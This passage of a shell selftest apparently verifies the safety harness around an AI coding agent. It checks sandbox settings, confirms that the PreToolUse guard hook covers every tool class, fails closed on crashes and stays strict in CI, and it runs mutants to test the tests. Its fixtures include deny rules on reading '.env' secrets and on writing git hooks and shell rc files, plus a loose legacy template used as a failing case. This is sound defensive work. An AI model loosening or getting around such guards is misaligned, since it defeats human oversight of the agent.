      if [ "$rc" -eq 1 ] && _has "$out" 'could not merge settings.json with settings.local.json'; then echo "selftest PASS: boundary a merge that cannot create its scratch file -> FAIL"; else echo "selftest FAIL: boundary a merge that cannot create its scratch file should FAIL (rc=$rc)"; st=1; fi
    fi
    d="$base/bp_bad_result"; _bp_mk "$d" '.sandbox.enabled = false'
    _bp_cell "whose result fails the grader -> FAIL" "$d" 1 'its result fails the boundary grader'
    d="$base/bp_unrecorded"; _bp_mk "$d" '.'; printf 'nothing recorded\n' > "$d/docs/plans/p.md"
    _bp_cell "whose sha256 is not recorded -> FAIL" "$d" 1 'sha256 is not recorded'
    d="$base/bp_edited"; _bp_mk "$d" '.'
    sed 's/api\.github\.com/api.github.org/' "$d/docs/patches/t.settings.patch" > "$d/pe.tmp" && mv "$d/pe.tmp" "$d/docs/patches/t.settings.patch"
    if ! grep -qF 'api.github.org' "$d/docs/patches/t.settings.patch"; then echo "selftest FAIL: boundary patch the edited-patch fixture was not built"; st=1; fi
    _bp_cell "edited after its sha256 was recorded -> FAIL" "$d" 1 'sha256 is not recorded'
    d="$base/bp_nopatch"; mkdir -p "$d/docs"; : > "$d/docs/ROADMAP-KIT.md"
    _bp_cell "no patch in a kit tree -> N/A" "$d" 0 'N/A: boundary patch leg - no docs/patches'
    d="$base/bp_adopter"; mkdir -p "$d"
    _bp_cell "not a kit tree -> N/A" "$d" 0 'N/A: boundary patch leg - not a kit-source tree'
    _bd_in=0; trap - EXIT
  else
    echo "selftest SKIP: static sandbox legs (jq absent)"
  fi

  # GUARD-SANDBOX-LINUX-CI-MEASURE: on the kit's own CI a sandbox SKIP (rc 3) must FAIL the job, or the
  # Linux leg can go unmeasured while the job stays green. Text pin on the step's rc-3 line: it must
  # carry `exit 1` and no `exit 0`, and the step carries no `continue-on-error`. The fixtures (good,
  # old exit-0 form, continue-on-error form) run on EVERY tree, so the negatives are load-bearing
  # everywhere. The pin on the real ci.yml is latched on the kit-only marker docs/ROADMAP-KIT.md (an
  # incepted adopter has its own ci.yml and no marker): marker present and ci.yml missing FAILs
  # (the export-face latch); marker absent is N/A.
  _gw_root=$(cd "$(dirname -- "$0")/.." && pwd)
  _gw_ci="$_gw_root/.github/workflows/ci.yml"
  _gw_ci_ok() {
    # $1 = a ci.yml-shaped file; 0 only if the rc-3 line exits 1 (never 0) and the step has no continue-on-error
    _cr_l=$(grep -F 'sandbox enforcement SKIPPED' "$1" 2>/dev/null)
    [ -n "$_cr_l" ] || return 1
    _has "$_cr_l" 'exit 0' && return 1
    _has "$_cr_l" 'exit 1' || return 1
    _cr_b=$(awk '/- name: Sandbox enforcement/ {f=1} f && /^      - name:/ && !/Sandbox enforcement/ {f=0} f {print}' "$1")
    [ -n "$_cr_b" ] || return 1
    _has "$_cr_b" 'continue-on-error' && return 1
    return 0
  }
  _gw_ci_fx() {  # $1 file, $2 the rc-3 exit, $3 an extra step line (may be empty)
    printf '%s\n' '      - name: Sandbox enforcement (fixture)' > "$1"
    [ -z "$3" ] || printf '%s\n' "$3" >> "$1"
    printf '%s\n' '        run: |' '          if [ "$rc" -eq 3 ]; then echo "::error::sandbox enforcement SKIPPED on CI"; '"$2"'; fi' '      - name: Next step' '        continue-on-error: true' >> "$1"
  }
  _gw_ci_fx "$base/ci_good.yml" 'exit 1' ''
  _gw_ci_fx "$base/ci_old.yml" 'exit 0' ''
  _gw_ci_fx "$base/ci_coe.yml" 'exit 1' '        continue-on-error: true'
  if _gw_ci_ok "$base/ci_good.yml"; then echo "selftest PASS: pin accepts the exit-1 rc-3 form (a later step's continue-on-error is out of scope)"; else echo "selftest FAIL: pin rejected the good fixture"; st=1; fi
  if _gw_ci_ok "$base/ci_old.yml"; then echo "selftest FAIL: the old exit-0 rc-3 form was accepted (pin is vacuous)"; st=1; else echo "selftest PASS: scratch ci.yml with the old exit-0 rc-3 form -> pin reds"; fi
  if _gw_ci_ok "$base/ci_coe.yml"; then echo "selftest FAIL: continue-on-error on the sandbox step was accepted (pin is vacuous)"; st=1; else echo "selftest PASS: scratch ci.yml with continue-on-error on the sandbox step -> pin reds"; fi
  if [ ! -f "$_gw_root/docs/ROADMAP-KIT.md" ]; then
    echo "selftest SKIP: ci.yml sandbox rc-3 pin on this tree (no kit marker: adopter, N/A)"
  elif [ ! -f "$_gw_ci" ]; then
    echo "selftest FAIL: kit tree has no .github/workflows/ci.yml, so the rc-3 pin cannot run (export-face latch)"; st=1
  elif _gw_ci_ok "$_gw_ci"; then echo "selftest PASS: ci.yml sandbox-enforcement step exits non-zero on rc 3 and has no continue-on-error (a SKIP fails the kit's CI)"
  else echo "selftest FAIL: ci.yml sandbox-enforcement step must exit non-zero on rc 3 (no exit 0, an exit 1) and carry no continue-on-error"; st=1
  fi

  # SWAS-354: the REAL tree. On a kit tree the shipped boundary patch passes its own legs (it applies to the committed settings.json or is
  # already applied, its result passes the grader, its sha256 is recorded) and the committed settings.json is graded once it claims the
  # boundary. An adopter export carries no docs/patches (export-ignored) and no kit marker: SKIP.
  if [ ! -f "$_gw_root/docs/ROADMAP-KIT.md" ]; then
    echo "selftest SKIP: the real-tree boundary cells (no kit marker: adopter, N/A)"
  elif ! command -v jq >/dev/null 2>&1; then
    echo "selftest SKIP: the real-tree boundary cells (jq absent)"
  else
    if out=$(_gw_boundary_patch_leg "$_gw_root" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ]; then echo "selftest PASS: the shipped boundary patch passes its legs on the real tree"; else echo "selftest FAIL: the shipped boundary patch fails its legs on the real tree: $out"; st=1; fi
    if out=$(_gw_boundary_leg "$_gw_root" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ]; then echo "selftest PASS: the committed settings.json passes the boundary leg on the real tree (graded, or N/A before the patch is applied)"; else echo "selftest FAIL: the committed settings.json fails the boundary leg on the real tree: $out"; st=1; fi
    # SWAS-462 pinning cells. POSITIVE: the real default merged with the real overlay passes the full grader and the tightness pin (the grader
    # passes any template the kit recommends).
    if out=$(_gw_template_check "$_gw_root" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has "$out" 'PASS: boundary: the shipped default merged with' && _has "$out" 'holds only denies and tight pins'; then echo "selftest PASS: the real default merged with the real overlay passes the full grader and the tightness pin"; else echo "selftest FAIL: the real default merged with the real overlay should pass the full grader and the tightness pin (rc=$rc): $out"; st=1; fi
    # LOAD-BEARING NEGATIVE: the OLD template's content (the retired sandbox-strict file), merged with the real default, FAILs the grader, naming the
    # wildcard host, the sockets, the home allowWrite, the weaker isolation and failIfUnavailable. If the grader stopped seeing these, this goes red.
    _ov_old="$base/ov_old_template.json"; _ov_oldm="$base/ov_old_merged.json"
    jq -n '{sandbox:{enabled:true,autoAllowBashIfSandboxed:false,allowUnsandboxedCommands:false,failIfUnavailable:false,enableWeakerNetworkIsolation:true,network:{allowedDomains:["*"],allowUnixSockets:["/var/run/docker.sock","~/.docker/run/docker.sock"]},filesystem:{allowWrite:["~","/private/tmp","/tmp","/private/var/folders","/var/folders"],denyWrite:["./.claude","./hooks","./.kit","./.git/hooks","./.git/config","./.mcp.json","~/.gitconfig","~/.config/git","~/.zshrc","~/.zshenv","~/.zprofile","~/.bashrc","~/.bash_profile","~/.profile"]}}}' > "$_ov_old"
    if _gw_merge_json "$_gw_root/.claude/settings.json" "$_ov_old" > "$_ov_oldm" 2>/dev/null; then
      if out=$(_gw_boundary_grade "$_ov_oldm" "the default merged with the old template" 2>&1); then rc=0; else rc=$?; fi
      _ov_miss=""
      for _ov_s in 'is not an exact host name' 'allowUnixSockets is not an empty list' 'allowWrite holds' 'enableWeakerNetworkIsolation is true' 'sandbox.failIfUnavailable is present and not the boolean true'; do
        _has "$out" "$_ov_s" || _ov_miss="$_ov_miss [$_ov_s]"
      done
      if [ "$rc" -eq 1 ] && [ -z "$_ov_miss" ]; then echo "selftest PASS: the old strict template merged with the real default FAILs the grader (wildcard host, sockets, home allowWrite, weaker isolation, failIfUnavailable)"; else echo "selftest FAIL: the old template merged with the real default should FAIL naming five gaps (rc=$rc, unnamed:$_ov_miss)"; st=1; fi
      if out=$(_gw_tight_check "$_gw_root/.claude/settings.json" "$_ov_oldm" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ] && _has "$out" 'sandbox.network.allowedDomains differs' && _has "$out" 'sandbox.filesystem.allowWrite differs' && _has "$out" 'sandbox.network.allowUnixSockets differs' && _has "$out" 'sandbox.enableWeakerNetworkIsolation differs'; then echo "selftest PASS: the tightness pin FAILs the old template merged with the real default (granting lists and a loosened scalar)"; else echo "selftest FAIL: the tightness pin should FAIL the old template merged with the real default (rc=$rc): $out"; st=1; fi
    else
      echo "selftest FAIL: the old-template negative could not be merged with the real default"; st=1
    fi
    # The tightness pin alone: a dropped deny row, and a tight scalar that is allowed, each on a merge of the real default.
    _ov_tm() {  # <name> <jq-filter over the merged default> <expected rc> <expected substring or empty>
      jq "$2" "$_gw_root/.claude/settings.json" > "$base/ov_tm.json"
      if out=$(_gw_tight_check "$_gw_root/.claude/settings.json" "$base/ov_tm.json" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq "$3" ] && { [ -z "$4" ] || _has "$out" "$4"; }; then echo "selftest PASS: tightness pin $1"; else echo "selftest FAIL: tightness pin $1 should exit $3 naming '$4' (rc=$rc): $out"; st=1; fi
    }
    _ov_tm "a denyWrite row dropped from the merge -> FAIL" 'del(.sandbox.filesystem.denyWrite[0])' 1 'sandbox.filesystem.denyWrite in the merged settings lacks a row of the default'
    _ov_tm "a permissions.deny list replaced by a scalar -> FAIL" '.permissions.deny = "x"' 1 'permissions.deny in the merged settings lacks a row of the default'
    _ov_tm "an extra deny row and failIfUnavailable true -> wired" '.sandbox.filesystem.denyWrite += ["./extra"] | .sandbox.failIfUnavailable = true' 0 ''
    _ov_tm "a merge adding sandbox.excludedCommands [git] -> FAIL (any other sandbox list must equal the default)" '.sandbox.excludedCommands = ["git"]' 1 'sandbox.excludedCommands differs from the default'
    _ov_tm "failIfUnavailable false -> FAIL (a scalar may differ only to its tight value)" '.sandbox.failIfUnavailable = false' 1 'sandbox.failIfUnavailable differs from the default'
  fi

  # SWAS-355: --boundary-only is the boundary leg ALONE (doctor --boundary): 0 graded or N/A, 1 FAIL, 2 UNVERIFIED. One grader, no new grading logic.
  if command -v jq >/dev/null 2>&1; then
    bo="$base/bo"; mkdir -p "$bo/claim/.claude" "$bo/noclaim/.claude" "$bo/badjson/.claude" "$bo/empty" "$bo/nojq" "$bo/stub"
    printf '{"sandbox":{"enabled":true,"filesystem":{"denyRead":["**/.env"]}}}\n' > "$bo/claim/.claude/settings.json"
    printf '{"permissions":{}}\n' > "$bo/noclaim/.claude/settings.json"
    printf '{"sandbox":\n' > "$bo/badjson/.claude/settings.json"
    if out=$(sh "$0" --boundary-only "$bo/claim" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has_line "$out" 'FAIL: boundary: denyRead lacks'; then echo "selftest PASS: --boundary-only on a settings.json that claims the boundary and fails the grader -> FAIL rc 1"; else echo "selftest FAIL: --boundary-only on a failing boundary claim should exit 1 with the grader's lines (rc=$rc): $out"; st=1; fi
    if out=$(sh "$0" --boundary-only "$bo/noclaim" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has_line "$out" 'N/A: boundary default'; then echo "selftest PASS: --boundary-only with no boundary claim -> N/A rc 0"; else echo "selftest FAIL: --boundary-only with no claim should be N/A rc 0 (rc=$rc): $out"; st=1; fi
    if out=$(sh "$0" --boundary-only "$bo/empty" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ]; then echo "selftest PASS: --boundary-only with no settings.json -> rc 0 (nothing to grade)"; else echo "selftest FAIL: --boundary-only with no settings.json should exit 0 (rc=$rc): $out"; st=1; fi
    if out=$(sh "$0" --boundary-only "$bo/badjson" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 2 ] && _has_line "$out" 'UNVERIFIED: jq could not read'; then echo "selftest PASS: --boundary-only on a settings file jq cannot read -> UNVERIFIED rc 2"; else echo "selftest FAIL: --boundary-only on an unreadable settings file should be UNVERIFIED rc 2 (rc=$rc): $out"; st=1; fi
    if out=$(PATH="$bo/nojq" /bin/sh "$0" --boundary-only "$bo/claim" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 2 ] && _has_line "$out" 'UNVERIFIED: jq absent'; then echo "selftest PASS: --boundary-only without jq -> UNVERIFIED rc 2 (never a pass)"; else echo "selftest FAIL: --boundary-only without jq should be UNVERIFIED rc 2 (rc=$rc): $out"; st=1; fi
    # a jq that prints a PARTIAL result and then fails reads as exactly one UNVERIFIED line, never a PASS, never an abort
    bo_jq=$(command -v jq)
    printf '%s\n' '#!/bin/sh' 'echo "{\"sandbox\":"' 'exit 2' > "$bo/stub/jq"; chmod +x "$bo/stub/jq"
    if out=$(PATH="$bo/stub:$PATH" sh "$0" --boundary-only "$bo/claim" 2>&1); then rc=0; else rc=$?; fi
    if bo_n=$(_grepx "$out" -c 'UNVERIFIED'); then :; fi
    if [ "$rc" -eq 2 ] && [ "$bo_n" -eq 1 ] && ! _has_line "$out" 'PASS'; then echo "selftest PASS: --boundary-only with a partial-then-fail jq -> exactly one UNVERIFIED line, rc 2"; else echo "selftest FAIL: a partial-then-fail jq should give one UNVERIFIED line and rc 2 (rc=$rc, lines=$bo_n): $out ($bo_jq)"; st=1; fi
    # mutant boundary-only-skips-grader: with the one grader call replaced, the failing claim must no longer FAIL (the failing cell above goes red)
    sed '/MUT-BOUNDARY-ONLY/s/_gw_boundary_leg "\$1"/return 0/' "$0" > "$bo/m.sh"
    if cmp -s "$0" "$bo/m.sh"; then echo "selftest FAIL: mutant boundary-only-skips-grader did not apply"; st=1
    elif ! sh -n "$bo/m.sh" 2>/dev/null; then echo "selftest FAIL: mutant boundary-only-skips-grader does not parse"; st=1
    else
      if out=$(sh "$bo/m.sh" --boundary-only "$bo/claim" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 1 ]; then echo "selftest FAIL: mutant boundary-only-skips-grader survived (the failing claim still fails)"; st=1; else echo "selftest PASS: mutant boundary-only-skips-grader is killed"; fi
    fi
  else
    echo "selftest SKIP: --boundary-only cells (jq absent)"
  fi

  # ── SWAS-900 GW-CRASH: a crash of guard.sh under the canonical hook command blocks the call (exit 2 + the stop line).
  # The command run is $GW_CANON itself (never retyped), under each outer shell present, with a tool-call JSON on stdin.
  _gc_in='{"tool_name":"Bash","tool_input":{"command":"true"}}'
  _gc_stop='the guard hook did not return a decision'
  _gc_proj="$base/gwcrash"; mkdir -p "$_gc_proj/.claude/hooks"
  _gc_stub() {  # $1 = the stub's body after the shebang
    printf '#!/bin/sh\n%s\n' "$1" > "$_gc_proj/.claude/hooks/guard.sh"
  }
  _gc_run() {  # $1 shell, $2 canonical command text -> sets _gc_rc and _gc_err
    _gc_rc=0
    # the whole pipeline sits in a group whose stderr is captured, so the selftest's own shell cannot print "Segmentation fault" etc.
    _gc_err=$( { printf '%s' "$_gc_in" | CLAUDE_PROJECT_DIR="$_gc_proj" "$1" -c "$2" >/dev/null; } 2>&1 ) || _gc_rc=$?
  }
  _gc_cell() {  # $1 cell id, $2 shell, $3 canonical text, $4 want rc, $5 want stop line (yes|no)
    _gc_run "$2" "$3"
    _gc_ok=0
    if [ "$_gc_rc" -eq "$4" ]; then _gc_ok=1; fi
    case "$5" in
      sig) case "$_gc_err" in *"$_gc_stop (rc 13"[5-9]")"*) ;; *) _gc_ok=0 ;; esac ;;
      no) case "$_gc_err" in *"$_gc_stop"*) _gc_ok=0 ;; esac ;;
    esac
    if [ "$_gc_ok" -eq 1 ]; then echo "selftest PASS: $1 -> rc $4"; else echo "selftest FAIL: $1 should give rc $4 (stop line: $5) (rc=$_gc_rc: $_gc_err)"; st=1; fi
  }
  _gc_mut_canon_all=$(printf '%s' "$GW_CANON" | sed 's/ || {.*$//')
  _gc_mut_canon_rc=$(printf '%s' "$GW_CANON" | sed 's/exit 2; }$/exit $rc; }/')
  _gc_ran=0
  _gc_bashpath=$(command -v bash 2>/dev/null) || _gc_bashpath=
  _gc_list="dash bash zsh"
  if [ -x /bin/bash ] && [ "$_gc_bashpath" != /bin/bash ]; then _gc_list="$_gc_list /bin/bash"; fi
  _gc_crash_stub() {  # $1 SEGV|BUS|KILL|STDIN
    case "$1" in
      STDIN) _gc_stub 'cat >/dev/null
kill -SEGV $$' ;;
      *) _gc_stub "kill -$1 \$\$" ;;
    esac
  }
  for _gc_sh in $_gc_list; do
    case "$_gc_sh" in
      /*) _gc_bin=$_gc_sh; _gc_tag=bin-bash ;;
      *) _gc_tag=$_gc_sh
         if ! _gc_bin=$(command -v "$_gc_sh" 2>/dev/null) || [ -z "$_gc_bin" ]; then
           echo "selftest SKIP: GW-CRASH-$_gc_sh: $_gc_sh not installed"; continue
         fi ;;
    esac
    _gc_ran=$((_gc_ran + 1))
    _gc_ver=$("$_gc_bin" --version 2>&1 | head -1) || _gc_ver=unknown
    echo "selftest INFO: GW-CRASH-$_gc_tag ran under $_gc_bin ($_gc_ver)"
    for _gc_sig in SEGV BUS KILL; do
      _gc_crash_stub "$_gc_sig"
      _gc_cell "GW-CRASH-$_gc_tag-$_gc_sig" "$_gc_bin" "$GW_CANON" 2 sig
    done
    _gc_crash_stub STDIN
    _gc_cell "GW-CRASH-STDIN-$_gc_tag" "$_gc_bin" "$GW_CANON" 2 sig
    _gc_stub 'exit 0'
    _gc_cell "GW-CRASH-CTL0-$_gc_tag" "$_gc_bin" "$GW_CANON" 0 no
    _gc_stub 'exit 2'
    _gc_cell "GW-CRASH-CTL2-$_gc_tag" "$_gc_bin" "$GW_CANON" 2 no
    # mutants: every crash stub must go red (rc not 2) under each mutant
    for _gc_mut in M-GW-CRASH:"$_gc_mut_canon_all" M-GW-CRASH-RC:"$_gc_mut_canon_rc"; do
      _gc_mname=${_gc_mut%%:*}; _gc_mtext=${_gc_mut#*:}
      if [ "$_gc_mtext" = "$GW_CANON" ]; then echo "selftest FAIL: mutant $_gc_mname did not change GW_CANON"; st=1; continue; fi
      _gc_surv=
      for _gc_sig in SEGV BUS KILL STDIN; do
        _gc_crash_stub "$_gc_sig"
        _gc_run "$_gc_bin" "$_gc_mtext"
        if [ "$_gc_rc" -eq 2 ]; then _gc_surv="$_gc_surv $_gc_sig"; fi
      done
      if [ -z "$_gc_surv" ]; then echo "selftest PASS: $_gc_mname-$_gc_tag is killed on all four crash stubs (rc not 2)"; else echo "selftest FAIL: mutant $_gc_mname survived under $_gc_tag on:$_gc_surv"; st=1; fi
    done
  done
  if [ "$_gc_ran" -eq 0 ]; then echo "selftest FAIL: GW-CRASH ran under no shell"; st=1; fi

  d="$base/full"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
  if check_dir "$d" >/dev/null 2>&1; then echo "selftest PASS: full matcher -> wired"; else echo "selftest FAIL: full matcher should be wired"; st=1; fi

  d="$base/wild"; mk "$d" '.*'
  if check_dir "$d" >/dev/null 2>&1; then echo "selftest PASS: .* matcher -> wired"; else echo "selftest FAIL: .* matcher should be wired"; st=1; fi

  # the older brownfield snippet (named tools, no mcp__ branch) must FAIL — the MCP class is dark
  d="$base/nomcp"; mk "$d" 'Bash|Write|Edit|NotebookEdit'
  if check_dir "$d" >/dev/null 2>&1; then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ]; then echo "selftest PASS: no-mcp matcher -> FAIL (MCP class dark)"; else echo "selftest FAIL: no-mcp matcher should FAIL (got $rc)"; st=1; fi

  # a degenerate single-char matcher must FAIL (anchored full-match, not substring)
  d="$base/degenerate"; mk "$d" '.'
  if check_dir "$d" >/dev/null 2>&1; then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ]; then echo "selftest PASS: '.' matcher -> FAIL (anchored, not substring)"; else echo "selftest FAIL: '.' matcher should FAIL (got $rc)"; st=1; fi

  # an over-narrow mcp matcher (one server only) must FAIL — needs a true mcp__* wildcard
  d="$base/narrowmcp"; mk "$d" 'Bash|Write|Edit|NotebookEdit|mcp__github__.*'
  if check_dir "$d" >/dev/null 2>&1; then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ]; then echo "selftest PASS: narrow-mcp matcher -> FAIL (needs mcp__* wildcard)"; else echo "selftest FAIL: narrow-mcp should FAIL (got $rc)"; st=1; fi

  d="$base/dark"; mk "$d" 'Read'
  if check_dir "$d" >/dev/null 2>&1; then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ]; then echo "selftest PASS: Read-only matcher -> FAIL (dark)"; else echo "selftest FAIL: Read-only matcher should FAIL (got $rc)"; st=1; fi

  d="$base/partial"; mk "$d" 'Bash'
  if check_dir "$d" >/dev/null 2>&1; then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ]; then echo "selftest PASS: Bash-only matcher -> FAIL (Write/Edit dark)"; else echo "selftest FAIL: Bash-only matcher should FAIL (got $rc)"; st=1; fi

  d="$base/empty"; mkdir -p "$d"
  if check_dir "$d" >/dev/null 2>&1; then rc=0; else rc=$?; fi
  if [ "$rc" -eq 1 ]; then echo "selftest PASS: no settings -> FAIL"; else echo "selftest FAIL: no settings should FAIL (got $rc)"; st=1; fi

  # ── SWAS-316 FC-L1 / FC-L2 — the canonical fail-closed command lock. mk_cmd <dir> <command> <kit|adopter>: a project
  # whose one PreToolUse guard hook runs <command>; kit adds the kit-source marker (docs/ROADMAP-KIT.md).
  if command -v jq >/dev/null 2>&1; then
    mk_cmd() {
      mk "$1" 'Bash|Write|Edit|NotebookEdit|mcp__.*'
      jq --arg c "$2" '.hooks.PreToolUse[0].hooks[0].command = $c' "$1/.claude/settings.json" > "$1/.claude/settings.json.new" && mv "$1/.claude/settings.json.new" "$1/.claude/settings.json"
      [ "$3" != kit ] || { mkdir -p "$1/docs"; : > "$1/docs/ROADMAP-KIT.md"; }
    }
    _gw_cmd_leg() {  # $1 label, $2 command, $3 kit|adopter, $4 expected rc, $5 expected fragment
      d="$base/cl_$1"; mk_cmd "$d" "$2" "$3"
      if out=$(_gw_canon_leg "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq "$4" ] && _has "$out" "$5"; then echo "selftest PASS: FC-L1 $1 -> rc $4"; else echo "selftest FAIL: FC-L1 $1 should give rc $4 naming '$5' (rc=$rc)"; st=1; fi
    }
    _gw_bare='sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard.sh"'
    _gw_nosuffix='[ -r "$CLAUDE_PROJECT_DIR/.claude/hooks/guard.sh" ] && sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard.sh"'
    _gw_onebyte=$(printf '%s' "$GW_CANON" | sed 's/"\$rc" = 2/"$rc" = 3/')
    _gw_cmd_leg canon_kit "$GW_CANON" kit 0 'PASS: every guard hook command is the canonical'
    _gw_cmd_leg bare_kit "$_gw_bare" kit 1 'FAIL: a PreToolUse hook command running guard.sh is not the canonical'
    _gw_cmd_leg nosuffix_kit "$_gw_nosuffix" kit 1 'FAIL: a PreToolUse hook command running guard.sh is not the canonical'
    _gw_cmd_leg onebyte_kit "$_gw_onebyte" kit 1 'FAIL: a PreToolUse hook command running guard.sh is not the canonical'
    _gw_cmd_leg bare_adopter "$_gw_bare" adopter 0 '  "command": "[ -r \"$CLAUDE_PROJECT_DIR/.claude/hooks/guard.sh\" ] && sh'
    _gw_cmd_leg warn_adopter "$_gw_nosuffix" adopter 0 'WARN: a PreToolUse hook command running guard.sh is not the canonical'
    _gw_cmd_leg canon_adopter "$GW_CANON" adopter 0 'PASS: every guard hook command is the canonical'
    # a second guard hook entry that is bare is a gap too, even when the first is canonical
    d="$base/cl_second_bare"; mk_cmd "$d" "$GW_CANON" kit
    jq --arg b "$_gw_bare" '.hooks.PreToolUse += [{"matcher":"Bash","hooks":[{"type":"command","command":$b}]}]' "$d/.claude/settings.json" > "$d/.claude/settings.json.new" && mv "$d/.claude/settings.json.new" "$d/.claude/settings.json"
    if out=$(_gw_canon_leg "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ]; then echo "selftest PASS: FC-L1 a canonical first hook and a bare second hook -> FAIL on the kit tree"; else echo "selftest FAIL: FC-L1 a bare second guard hook should FAIL (rc=$rc)"; st=1; fi
    # integrated: a bare adopter tree is still WARN-only through check_dir (rc 0), a bare kit tree is red
    d="$base/cl_int_adopter"; mk_cmd "$d" "$_gw_bare" adopter
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 0 ] && _has_line "$out" 'WARN: a PreToolUse hook command'; then echo "selftest PASS: FC-L1 check_dir on an adopter tree with the bare command -> WARN, still wired"; else echo "selftest FAIL: FC-L1 an adopter tree with the bare command should WARN and stay wired (rc=$rc)"; st=1; fi
    d="$base/cl_int_kit"; mk_cmd "$d" "$_gw_bare" kit
    if out=$(check_dir "$d" 2>&1); then rc=0; else rc=$?; fi
    if [ "$rc" -eq 1 ] && _has_line "$out" 'FAIL: a PreToolUse hook command'; then echo "selftest PASS: FC-L1 check_dir on a kit tree with the bare command -> FAIL"; else echo "selftest FAIL: FC-L1 a kit tree with the bare command should FAIL (rc=$rc)"; st=1; fi

    # FC-L2: the brownfield fences. A kit fixture carries a copy of the real doc (or a mutant of it).
    _gw_bf_real="$_gw_root/docs/adoption/brownfield.md"
    _gw_bf_leg() {  # $1 label, $2 expected rc, $3 awk program ('' = leave the doc as is; 'none' = no doc)
      d="$base/bf_$1"; mkdir -p "$d/docs/adoption"; : > "$d/docs/ROADMAP-KIT.md"
      if [ "$3" = none ]; then :; elif [ -z "$3" ]; then cp "$_gw_bf_real" "$d/docs/adoption/brownfield.md"; else awk "$3" "$_gw_bf_real" > "$d/docs/adoption/brownfield.md"; fi
      if out=$(_gw_brownfield_leg "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq "$2" ]; then echo "selftest PASS: FC-L2 $1 -> rc $2"; else echo "selftest FAIL: FC-L2 $1 should give rc $2 (rc=$rc)"; st=1; fi
    }
    if [ -f "$_gw_bf_real" ]; then
      _gw_bf_leg real 0 ''
      _gw_bf_leg onebyte_first 1 '/"type": "command"/ && /guard.sh/ && !d { sub(/exit 2;/, "exit 3;"); d=1 } { print }'
      _gw_bf_leg onebyte_second 1 '/"type": "command"/ && /guard.sh/ { n++; if (n == 2) sub(/exit 2;/, "exit 3;") } { print }'
      _gw_bf_leg bare_fences 1 '/"type": "command"/ && /guard.sh/ { print "{ \"type\": \"command\", \"command\": \"sh guard.sh\" }"; next } { print }'
      _gw_bf_leg no_fence 1 '/"type": "command"/ && /guard.sh/ { next } { print }'
      _gw_bf_leg missing_doc 1 none
      d="$base/bf_adopter"; mkdir -p "$d"
      if out=$(_gw_brownfield_leg "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq 0 ] && _has_line "$out" 'N/A'; then echo "selftest PASS: FC-L2 an adopter tree -> N/A"; else echo "selftest FAIL: FC-L2 an adopter tree should be N/A (rc=$rc)"; st=1; fi
    else
      echo "selftest FAIL: FC-L2 cannot find docs/adoption/brownfield.md at $_gw_bf_real"; st=1
    fi

    # GNL-D1, D2, D3, D5: the day-one text. A kit fixture holds copies of the real documents; each mutant edits one copy.
    _gw_dn_files='CLAUDE.md AGENTS.md templates/PROJECT-CLAUDE-TEMPLATE.md START-HERE.md docs/operations/runtime-guards.md docs/enterprise/platform-safety-boundary.md CHANGELOG.md'
    _gw_dn_fx() {  # $1 label -> $d = a kit-source fixture holding copies of the real day-one documents
      d="$base/dn_$1"; mkdir -p "$d/docs/operations" "$d/docs/enterprise" "$d/templates"; : > "$d/docs/ROADMAP-KIT.md"
      for _dn_x in $_gw_dn_files; do cp "$_gw_root/$_dn_x" "$d/$_dn_x"; done
    }
    _gw_dn_drop() {  # $1 file in $d, $2 a fixed string: delete every line carrying it
      grep -vF -- "$2" "$d/$1" > "$d/$1.new" || :
      mv "$d/$1.new" "$d/$1"
    }
    _gw_dn_leg() {  # $1 label, $2 expected rc, $3 expected output fragment
      if out=$(_gw_dayone_text_leg "$d" 2>&1); then rc=0; else rc=$?; fi
      if [ "$rc" -eq "$2" ] && _has "$out" "$3"; then echo "selftest PASS: $1 -> rc $2"; else echo "selftest FAIL: $1 should give rc $2 naming '$3' (rc=$rc: $out)"; st=1; fi
    }
    _gw_dn_fx real
    _gw_dn_leg 'GNL-D1/D2/D3/D5 the real day-one text' 0 'PASS: the day-one launch-directory text is in place'
    _gw_dn_fx d1_all
    for _dn_c in CLAUDE.md AGENTS.md templates/PROJECT-CLAUDE-TEMPLATE.md; do _gw_dn_drop "$_dn_c" "Start the session in this repository's root"; done
    _gw_dn_leg 'GNL-D1 mutant: the sentence removed uniformly from every carrier (the byte lock cannot see this)' 1 '(GNL-D1)'
    _gw_dn_fx d1_one
    _gw_dn_drop AGENTS.md "Start the session in this repository's root"
    _gw_dn_leg 'GNL-D1 mutant: the sentence removed from one carrier' 1 '(GNL-D1)'
    _gw_dn_fx d2
    _gw_dn_drop START-HERE.md 'Start your agent session in the project root'
    _gw_dn_leg 'GNL-D2 mutant: the START-HERE box deleted' 1 '(GNL-D2)'
    _gw_dn_fx d3_old
    printf '%s\n' '- Ceiling: a deleted or unrunnable `guard.sh` exits before any trap exists; that is held by `guard-wired.sh` and the control-plane write deny.' >> "$d/docs/operations/runtime-guards.md"
    _gw_dn_leg 'GNL-D3 mutant: the old runtime-guards claim restored' 1 'again claims a deleted or unrunnable guard.sh is held'
    _gw_dn_fx d3_head
    _gw_dn_drop docs/operations/runtime-guards.md '### Is the guard loaded? (the launch directory)'
